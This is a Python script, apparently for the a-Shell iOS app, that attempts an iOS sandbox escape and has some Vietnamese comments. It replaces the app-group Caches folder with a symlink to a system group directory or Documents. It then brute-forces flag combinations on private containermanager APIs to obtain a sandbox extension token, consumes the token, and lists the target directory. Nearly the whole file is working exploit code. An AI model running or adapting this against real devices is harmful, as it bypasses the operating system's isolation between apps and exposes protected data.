#!/usr/bin/env python3
# wqfiles_port.py v12 — entitlement check + full combo brute force + 2 target
import os, sys, ctypes, shutil

def p(*a): print(*a, flush=True)

GROUP_ID = "group.AsheKube.a-Shell"
GROUP_CONTAINER = "/private/var/mobile/Containers/Shared/AppGroup/92AF9389-16DE-4834-9D32-9B32AB0F8639"
CACHES = f"{GROUP_CONTAINER}/Library/Caches"
TARGET_SG = "/private/var/containers/Shared/SystemGroup"
TARGET_DOCS = os.path.expanduser("~/Documents")

def setup_symlink(target):
    try:
        if os.path.islink(CACHES): os.unlink(CACHES)
        elif os.path.isdir(CACHES): shutil.rmtree(CACHES)
        elif os.path.exists(CACHES): os.unlink(CACHES)
        os.makedirs(os.path.dirname(CACHES), exist_ok=True)
        os.symlink(target, CACHES)
        return True
    except Exception as e:
        p(f"    symlink err: {e}")
        return False

def main():
    p("=== v12 ===")

    # 1. entitlement check
    p("\n[1] SecTask entitlement check:")
    try:
        sec = ctypes.CDLL("/System/Library/Frameworks/Security.framework/Security")
        cf  = ctypes.CDLL("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation")
        cf.CFStringCreateWithCString.restype = ctypes.c_void_p
        cf.CFStringCreateWithCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32]
        sec.SecTaskCreateFromSelf.restype = ctypes.c_void_p
        sec.SecTaskCreateFromSelf.argtypes = [ctypes.c_void_p]
        sec.SecTaskCopyValueForEntitlement.restype = ctypes.c_void_p
        sec.SecTaskCopyValueForEntitlement.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p]
        task = sec.SecTaskCreateFromSelf(None)
        p(f"    task={task}")
        if task:
            key = cf.CFStringCreateWithCString(None, b"com.apple.security.application-groups", 0x08000100)
            val = sec.SecTaskCopyValueForEntitlement(task, key, None)
            p(f"    app-groups entitlement ptr={val} ({'PRESENT' if val else 'MISSING'})")
    except Exception as e:
        p(f"    entitlement check err: {e}")

    # 2. load libs
    cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    xpc = ctypes.CDLL("/usr/lib/system/libxpc.dylib")
    sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")

    cm.container_query_create.restype = ctypes.c_void_p
    cm.container_query_create.argtypes = []
    cm.container_query_set_class.restype = None
    cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_set_group_identifiers.restype = None
    cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    cm.container_query_operation_set_part.restype = None
    cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_operation_set_flags.restype = None
    cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_get_single_result.restype = ctypes.c_void_p
    cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    cm.container_query_free.restype = None
    cm.container_query_free.argtypes = [ctypes.c_void_p]
    cm.container_copy_sandbox_token.restype = ctypes.c_char_p
    cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    cm.container_object_get_path.restype = ctypes.c_char_p
    cm.container_object_get_path.argtypes = [ctypes.c_void_p]

    has_transient = hasattr(cm, "container_query_set_transient")
    has_include   = hasattr(cm, "container_query_set_include_other_owners")
    p(f"\n    has set_transient: {has_transient}")
    p(f"    has set_include_other_owners: {has_include}")
    if has_transient:
        cm.container_query_set_transient.restype = None
        cm.container_query_set_transient.argtypes = [ctypes.c_void_p, ctypes.c_bool]
    if has_include:
        cm.container_query_set_include_other_owners.restype = None
        cm.container_query_set_include_other_owners.argtypes = [ctypes.c_void_p, ctypes.c_bool]

    xpc.xpc_string_create.restype = ctypes.c_void_p
    xpc.xpc_string_create.argtypes = [ctypes.c_char_p]
    sb.sandbox_extension_consume.restype = ctypes.c_int64
    sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]

    FLAGS = [("std", 0x0000008000000000), ("alt", 0x0000000800000000), ("zero", 0)]

    def query_token(flags, transient, include):
        q = cm.container_query_create()
        if not q: return None
        try:
            ident = xpc.xpc_string_create(GROUP_ID.encode())
            cm.container_query_set_class(q, 7)
            cm.container_query_set_group_identifiers(q, ident)
            cm.container_query_operation_set_part(q, 3)
            cm.container_query_operation_set_flags(q, flags)
            if has_transient and transient:
                cm.container_query_set_transient(q, True)
            if has_include and include:
                cm.container_query_set_include_other_owners(q, True)
            r = cm.container_query_get_single_result(q)
            if not r: return None
            tok = cm.container_copy_sandbox_token(r)
            return tok
        finally:
            cm.container_query_free(q)

    # 3. brute force per target
    token = None
    for label, target in [("own_docs", TARGET_DOCS), ("system_group", TARGET_SG)]:
        p(f"\n[2] Target={label} ({target})")
        if not setup_symlink(target):
            continue
        for fname, flags in FLAGS:
            for transient in (False, True):
                for include in (False, True):
                    tok = query_token(flags, transient, include)
                    mark = f"token={tok[:40] if tok else None}"
                    if tok:
                        p(f"  {fname} tr={int(transient)} inc={int(include)} -> {mark}")
                        token = tok
                        break
                    # in gọn: chỉ in khi thất bại
                    p(f"  {fname} tr={int(transient)} inc={int(include)} -> None")
                if token: break
            if token: break
        if token: break

    if not token:
        p("\n[!] Không có token — hết combo. Xem mục [1] entitlement.")
        sys.exit(2)

    p(f"\n[3] Consume: {token[:60]!r}...")
    handle = sb.sandbox_extension_consume(token)
    p(f"    handle={handle}")
    if handle < 0:
        p("[!] consume thất bại"); sys.exit(3)

    # listdir target đã thành công
    p(f"\n[4] listdir {target}")
    try:
        items = os.listdir(target)
        p(f"[+] SUCCESS: {len(items)} mục")
        for it in items[:10]: p(f"    {it}")
    except Exception as e:
        p(f"[!] err: {e}")

if __name__ == "__main__":
    main()
